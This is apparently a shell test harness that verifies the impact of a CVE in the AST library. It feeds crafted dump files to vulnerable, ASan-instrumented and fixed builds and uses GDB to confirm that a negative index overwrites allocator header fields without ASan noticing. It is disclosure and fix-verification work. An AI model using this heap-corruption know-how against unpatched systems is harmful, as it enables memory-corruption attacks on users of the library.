#!/bin/sh
# AST allocator-header impact sweep for CVE-2026-138373.
# Uses the already-built real-API drivers from ../realpath (no rebuild).
# The dump-controlled negative index reaches invperm's own 24-byte AST
# Memory header: k=-2 -> size low word, k=-4 -> magic low word,
# k=-6 -> next-pointer low word. GDB reads the live header before and
# after the sink loop at frame.c:14397 -> frame.c:14417.
set -u
D=$(cd "$(dirname "$0")" && pwd)
cd "$D" || exit 1
mkdir -p evidence dumps
: > evidence/run.log

P=0
F=0
emit() { printf '%s\n' "$1" | tee -a evidence/run.log; }
pass() { emit "PASS $1"; P=$((P + 1)); }
fail() { emit "FAIL $1"; F=$((F + 1)); }
has() { grep -q -- "$2" "$1"; }
sha() { sha256sum "$1" | cut -d' ' -f1; }
pin() { [ "$(sha "$3")" = "$2" ] && pass "$1" || fail "$1"; }

R=../realpath
[ -x "$R/gen-rt-plain" ] && [ -x "$R/gen-rt-asan" ] &&
   [ -x "$R/gen-rt-fixed" ] && pass realpath-drivers-present ||
   fail realpath-drivers-present

# --- pins ------------------------------------------------------------------
pin pin-control f44af65c16b2342a949d347e3db084e1683b80255979a4d7314036b6a3c3155d dumps/h-control.ast
pin pin-size 81441e35f67cdcfd6c55941afa8c8747b210d5c2434ef43e37694725060911cd dumps/h-size.ast
pin pin-size1 6dc8686496c2a5becd88680c2af5f9c1c71111ff23bcb57d6a4384bbfdac7e6c dumps/h-size1.ast
pin pin-magic b764aeb5a0f1e71f4cae9ae4c6b031c27f821ac2b09cd333a9cabb42ca171864 dumps/h-magic.ast
pin pin-next f355fb621ecc82affb10a3ba18d6ae3585199fbaae128255bf2bb4f9686297dd dumps/h-next.ast

# --- GDB live-header readback ----------------------------------------------
for d in h-control h-size h-size1 h-magic h-next; do
   gdb -q -batch \
      -ex 'set pagination off' \
      -ex 'break frame.c:14397' \
      -ex 'break frame.c:14417' \
      -ex "run rt ../header/dumps/$d.ast evidence/gdb-$d-out.ast" \
      -ex 'printf "BEFORE invperm=%p next=%lx magic=%lx size=%lx\n", invperm, *(unsigned long*)((char*)invperm-24), *(unsigned long*)((char*)invperm-16), *(unsigned long*)((char*)invperm-8)' \
      -ex 'continue' \
      -ex 'printf "AFTER  invperm=%p next=%lx magic=%lx size=%lx\n", invperm, *(unsigned long*)((char*)invperm-24), *(unsigned long*)((char*)invperm-16), *(unsigned long*)((char*)invperm-8)' \
      "$R/gen-rt-plain" >"evidence/gdb-$d.out" 2>&1
   grep '^BEFORE' "evidence/gdb-$d.out" >"evidence/gdb-$d-before.txt"
   grep '^AFTER' "evidence/gdb-$d.out" >"evidence/gdb-$d-after.txt"
   [ -s "evidence/gdb-$d-before.txt" ] && [ -s "evidence/gdb-$d-after.txt" ] &&
      pass "gdb-readback-$d" || fail "gdb-readback-$d"
done

has evidence/gdb-h-control-before.txt ' size=c$' &&
   has evidence/gdb-h-control-after.txt ' size=c$' &&
   pass control-header-unchanged || fail control-header-unchanged

has evidence/gdb-h-size-after.txt ' size=0$' &&
   pass size-low-word-zero-from-axis0 || fail size-low-word-zero-from-axis0
has evidence/gdb-h-size1-after.txt ' size=1$' &&
   pass size-low-word-one-from-axis1 || fail size-low-word-one-from-axis1
has evidence/gdb-h-magic-after.txt 'magic=[0-9a-f]\{8\}00000000 size=c$' &&
   pass magic-low-word-zeroed || fail magic-low-word-zeroed
has evidence/gdb-h-next-after.txt ' next=1 magic=' &&
   pass next-pointer-low-word-one || fail next-pointer-low-word-one

# --- ASan is blind to writes inside AST's own header -----------------------
for d in h-size h-size1 h-magic h-next; do
   env ASAN_OPTIONS=detect_leaks=0 "$R/gen-rt-asan" rt "dumps/$d.ast" \
      "evidence/asan-$d-out.ast" >"evidence/asan-$d.out" 2>&1
   rc=$?
   if ! has "evidence/asan-$d.out" 'AddressSanitizer' && [ "$rc" -ne 0 ]; then
      pass "asan-blind-$d"
   else
      fail "asan-blind-$d"
   fi
done

# --- released 9.6.0 rejects the same dumps at load -------------------------
for d in h-size h-size1 h-magic h-next; do
   "$R/gen-rt-fixed" rt "dumps/$d.ast" "evidence/fixed-$d-out.ast" \
      >"evidence/fixed-$d.out" 2>&1
   has "evidence/fixed-$d.out" 'Invalid axis permutation array' &&
      pass "fixed-rejects-$d" || fail "fixed-rejects-$d"
done
"$R/gen-rt-fixed" rt dumps/h-control.ast evidence/fixed-control-out.ast \
   >evidence/fixed-control.out 2>&1
has evidence/fixed-control.out 'WRITE result=1' &&
   pass fixed-control-clean || fail fixed-control-clean

{
   printf 'HEADER_CONTROL_BEFORE=%s\n' "$(cat evidence/gdb-h-control-before.txt)"
   printf 'HEADER_CONTROL_AFTER=%s\n' "$(cat evidence/gdb-h-control-after.txt)"
   printf 'HEADER_SIZE_BEFORE=%s\n' "$(cat evidence/gdb-h-size-before.txt)"
   printf 'HEADER_SIZE_AFTER=%s\n' "$(cat evidence/gdb-h-size-after.txt)"
   printf 'HEADER_SIZE1_AFTER=%s\n' "$(cat evidence/gdb-h-size1-after.txt)"
   printf 'HEADER_MAGIC_AFTER=%s\n' "$(cat evidence/gdb-h-magic-after.txt)"
   printf 'HEADER_NEXT_AFTER=%s\n' "$(cat evidence/gdb-h-next-after.txt)"
   printf 'ASAN_NEGATIVE=header writes stay inside the 36-byte malloc region; no AddressSanitizer report\n'
   printf 'FIXED_MESSAGE=%s\n' "$(grep -m1 'Invalid axis permutation' evidence/fixed-h-size.out)"
} > evidence/observations.txt
[ -s evidence/observations.txt ] && pass recorded-observations ||
   fail recorded-observations

emit "RUN_HEADER_OK $P PASS / $F FAIL"
[ "$F" -eq 0 ]
